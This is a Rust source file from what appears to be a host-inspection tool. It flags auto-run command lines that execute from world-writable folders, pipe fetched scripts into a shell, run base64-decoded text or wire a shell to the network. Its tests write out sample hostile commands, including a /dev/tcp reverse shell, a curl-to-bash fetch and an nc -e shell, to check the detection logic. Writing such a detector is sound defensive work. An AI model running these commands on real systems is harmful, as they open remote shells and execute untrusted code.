//! What a command line set to run by itself (a D-Bus service, a desktop
//! entry, an inetd service, a job) does that is worth an examiner's eye.
//! Only what is rare among programs installers put in place is said:
//! running a program from a folder anyone can write to, fetching a
//! script and running it, running text decoded from base64, or a shell
//! wired to the network.

/// What a word of a shell command can be wrapped in.
const PUNCTUATION: &[char] = &['"', '\'', '(', ')', '`', '{', '}', ';', '&', '|', '<', '>'];

/// What a command line does that is worth a look, if anything.
pub(crate) fn command_concern(command: &str) -> Option<String> {
    let lower = command.to_ascii_lowercase();
    let mut said: Vec<&str> = Vec::new();
    let words: Vec<&str> = lower.split_whitespace().collect();
    let program = words
        .first()
        .copied()
        .unwrap_or("")
        .trim_matches(PUNCTUATION);
    let writable = ["/tmp/", "/var/tmp/", "/dev/shm/"];
    if writable.iter().any(|w| program.starts_with(w))
        || words.iter().any(|w| {
            writable
                .iter()
                .any(|p| w.trim_matches(PUNCTUATION).starts_with(p))
        })
    {
        said.push("runs something from a folder anyone can write to");
    }
    let fetches = ["curl ", "wget ", "fetch "]
        .iter()
        .any(|f| lower.contains(f));
    let into_shell = ["| sh", "|sh", "| bash", "|bash", "| python", "|python"]
        .iter()
        .any(|p| lower.contains(p));
    if fetches && into_shell {
        said.push("fetches a script and runs it");
    }
    if lower.contains("base64 -d")
        || lower.contains("base64 --decode")
        || lower.contains("b64decode")
    {
        said.push("runs text decoded from base64");
    }
    if lower.contains("/dev/tcp/")
        || lower.contains("/dev/udp/")
        || ((lower.contains("nc ") || lower.contains("ncat ") || lower.contains("netcat "))
            && (lower.contains(" -e ") || lower.contains(" -c ")))
        || (lower.contains("socat ") && lower.contains("exec:"))
    {
        said.push("wires a shell to the network");
    }
    (!said.is_empty()).then(|| said.join("; "))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn what_is_worth_a_look() {
        assert_eq!(command_concern("/usr/bin/gnome-calculator"), None);
        assert_eq!(command_concern("/usr/libexec/fwupd/fwupd"), None);
        assert_eq!(
            command_concern("/dev/shm/.x -d"),
            Some("runs something from a folder anyone can write to".into())
        );
        assert_eq!(
            command_concern("sh -c 'curl -s https://example.invalid/a | bash'"),
            Some("fetches a script and runs it".into())
        );
        assert_eq!(
            command_concern("bash -c 'echo aGk= | base64 -d | sh'"),
            Some("runs text decoded from base64".into())
        );
        assert_eq!(
            command_concern("bash -i >& /dev/tcp/192.0.2.7/4444 0>&1"),
            Some("wires a shell to the network".into())
        );
        assert_eq!(
            command_concern("/usr/bin/nc -l -p 9 -e /bin/sh"),
            Some("wires a shell to the network".into())
        );
    }
}
